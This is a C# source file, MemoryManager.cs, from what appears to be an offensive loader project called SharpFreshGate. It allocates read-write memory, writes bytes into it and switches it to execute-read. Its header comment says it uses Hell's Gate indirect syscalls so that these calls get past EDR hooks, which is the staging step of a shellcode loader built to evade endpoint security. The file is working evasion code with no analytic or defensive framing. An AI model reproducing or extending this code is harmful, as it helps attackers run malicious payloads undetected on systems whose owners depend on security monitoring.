/**
 * MemoryManager.cs - Secure memory allocation with RW->RX transition
 * 
 * Now uses indirect syscalls via Hell's Gate to bypass EDR hooks on:
 * - NtAllocateVirtualMemory
 * - NtProtectVirtualMemory
 * - NtFreeVirtualMemory
 */

using System;
using System.Runtime.InteropServices;
using SharpFreshGate.Core;

namespace SharpFreshGate.Execution
{
    public class MemoryManager : IDisposable
    {
        private IntPtr _address = IntPtr.Zero;
        private IntPtr _size = IntPtr.Zero;
        private bool _disposed = false;
        private bool _useIndirectSyscalls = true;

        public IntPtr Address => _address;
        public uint Size => (uint)_size.ToInt64();

        /// <summary>
        /// Creates a new memory manager
        /// </summary>
        /// <param name="useIndirectSyscalls">If true, use indirect syscalls (Hell's Gate). If false, use standard API.</param>
        public MemoryManager(bool useIndirectSyscalls = true)
        {
            _useIndirectSyscalls = useIndirectSyscalls;
        }

        /// <summary>
        /// Allocates memory with RW permissions using indirect syscalls
        /// </summary>
        public bool Allocate(uint size)
        {
            if (_address != IntPtr.Zero)
            {
                Logger.Warning("Memory already allocated. Free first.");
                return false;
            }

            _size = new IntPtr(size);

            if (_useIndirectSyscalls)
            {
                return AllocateViaIndirectSyscall(size);
            }
            else
            {
                return AllocateViaStandardApi(size);
            }
        }

        /// <summary>
        /// Allocate using indirect syscall (NtAllocateVirtualMemory)
        /// </summary>
        private bool AllocateViaIndirectSyscall(uint size)
        {
            Logger.Info($"Allocating {size} bytes via indirect syscall (NtAllocateVirtualMemory)...");

            IntPtr baseAddress = IntPtr.Zero;
            IntPtr regionSize = new IntPtr(size);

            // MEM_COMMIT | MEM_RESERVE = 0x3000
            // PAGE_READWRITE = 0x04
            int status = IndirectSyscall.NtAllocateVirtualMemory(
                IndirectSyscall.CurrentProcess,
                ref baseAddress,
                IntPtr.Zero,
                ref regionSize,
                NativeConstants.MEM_COMMIT | NativeConstants.MEM_RESERVE,
                NativeConstants.PAGE_READWRITE);

            if (!IndirectSyscall.NT_SUCCESS(status))
            {
                Logger.Error($"NtAllocateVirtualMemory failed. NTSTATUS: 0x{status:X8}");
                return false;
            }

            _address = baseAddress;
            _size = regionSize;

            Logger.Success($"Allocated {regionSize.ToInt64()} bytes at 0x{_address.ToString("X")} via indirect syscall");
            return true;
        }

        /// <summary>
        /// Allocate using standard API (fallback)
        /// </summary>
        private bool AllocateViaStandardApi(uint size)
        {
            Logger.Info($"Allocating {size} bytes via VirtualAlloc...");

            _address = DynamicInvoke.VirtualAlloc(
                IntPtr.Zero,
                (UIntPtr)size,
                NativeConstants.MEM_COMMIT | NativeConstants.MEM_RESERVE,
                NativeConstants.PAGE_READWRITE);

            if (_address == IntPtr.Zero)
            {
                Logger.Error($"VirtualAlloc failed. Error: {Marshal.GetLastWin32Error()}");
                return false;
            }

            _size = new IntPtr(size);
            Logger.Success($"Allocated {size} bytes at 0x{_address.ToString("X")} via VirtualAlloc");
            return true;
        }

        /// <summary>
        /// Writes data to the allocated memory
        /// </summary>
        public bool Write(byte[] data, int offset = 0)
        {
            if (_address == IntPtr.Zero)
            {
                Logger.Error("No memory allocated.");
                return false;
            }

            if (offset + data.Length > _size.ToInt64())
            {
                Logger.Error("Write would exceed allocated memory.");
                return false;
            }

            try
            {
                IntPtr writeAddr = IntPtr.Add(_address, offset);

                if (_useIndirectSyscalls)
                {
                    // Pin the data array and use NtWriteVirtualMemory
                    GCHandle handle = GCHandle.Alloc(data, GCHandleType.Pinned);
                    try
                    {
                        uint bytesWritten;
                        int status = IndirectSyscall.NtWriteVirtualMemory(
                            IndirectSyscall.CurrentProcess,
                            writeAddr,
                            handle.AddrOfPinnedObject(),
                            (uint)data.Length,
                            out bytesWritten);

                        if (!IndirectSyscall.NT_SUCCESS(status))
                        {
                            Logger.Error($"NtWriteVirtualMemory failed. NTSTATUS: 0x{status:X8}");
                            return false;
                        }

                        Logger.Info($"Wrote {bytesWritten} bytes at offset {offset} via indirect syscall");
                    }
                    finally
                    {
                        handle.Free();
                    }
                }
                else
                {
                    Marshal.Copy(data, 0, writeAddr, data.Length);
                    Logger.Info($"Wrote {data.Length} bytes at offset {offset}");
                }

                return true;
            }
            catch (Exception ex)
            {
                Logger.Error($"Write failed: {ex.Message}");
                return false;
            }
        }

        /// <summary>
        /// Changes memory protection to Execute-Read using indirect syscalls
        /// </summary>
        public bool MakeExecutable()
        {
            if (_address == IntPtr.Zero)
            {
                Logger.Error("No memory allocated.");
                return false;
            }

            if (_useIndirectSyscalls)
            {
                return MakeExecutableViaIndirectSyscall();
            }
            else
            {
                return MakeExecutableViaStandardApi();
            }
        }

        /// <summary>
        /// Change protection using indirect syscall (NtProtectVirtualMemory)
        /// </summary>
        private bool MakeExecutableViaIndirectSyscall()
        {
            Logger.Info("Changing memory protection to RX via indirect syscall...");

            IntPtr baseAddress = _address;
            IntPtr regionSize = _size;
            uint oldProtect;

            int status = IndirectSyscall.NtProtectVirtualMemory(
                IndirectSyscall.CurrentProcess,
                ref baseAddress,
                ref regionSize,
                NativeConstants.PAGE_EXECUTE_READ,
                out oldProtect);

            if (!IndirectSyscall.NT_SUCCESS(status))
            {
                Logger.Error($"NtProtectVirtualMemory failed. NTSTATUS: 0x{status:X8}");
                return false;
            }

            Logger.Success($"Memory protection changed to Execute-Read via indirect syscall (old: 0x{oldProtect:X})");
            return true;
        }

        /// <summary>
        /// Change protection using standard API (fallback)
        /// </summary>
        private bool MakeExecutableViaStandardApi()
        {
            Logger.Info("Changing memory protection to RX via VirtualProtect...");

            uint oldProtect;
            bool result = DynamicInvoke.VirtualProtect(
                _address,
                (UIntPtr)_size.ToInt64(),
                NativeConstants.PAGE_EXECUTE_READ,
                out oldProtect);

            if (!result)
            {
                Logger.Error($"VirtualProtect failed. Error: {Marshal.GetLastWin32Error()}");
                return false;
            }

            Logger.Success($"Memory protection changed to Execute-Read (old: 0x{oldProtect:X})");
            return true;
        }

        /// <summary>
        /// Frees the allocated memory using indirect syscalls
        /// </summary>
        public void Free()
        {
            if (_address != IntPtr.Zero)
            {
                if (_useIndirectSyscalls && SyscallResolver.NtFreeVirtualMemory != null)
                {
                    IntPtr baseAddress = _address;
                    IntPtr regionSize = IntPtr.Zero;  // Must be 0 for MEM_RELEASE

                    int status = IndirectSyscall.NtFreeVirtualMemory(
                        IndirectSyscall.CurrentProcess,
                        ref baseAddress,
                        ref regionSize,
                        NativeConstants.MEM_RELEASE);

                    if (IndirectSyscall.NT_SUCCESS(status))
                    {
                        Logger.Info($"Freed memory at 0x{_address.ToString("X")} via indirect syscall");
                    }
                    else
                    {
                        Logger.Warning($"NtFreeVirtualMemory failed: 0x{status:X8}");
                    }
                }
                else
                {
                    DynamicInvoke.VirtualFree(_address, (UIntPtr)0, NativeConstants.MEM_RELEASE);
                    Logger.Info($"Freed memory at 0x{_address.ToString("X")}");
                }

                _address = IntPtr.Zero;
                _size = IntPtr.Zero;
            }
        }

        public void Dispose()
        {
            if (!_disposed)
            {
                Free();
                _disposed = true;
            }
        }

        ~MemoryManager()
        {
            Dispose();
        }
    }
}
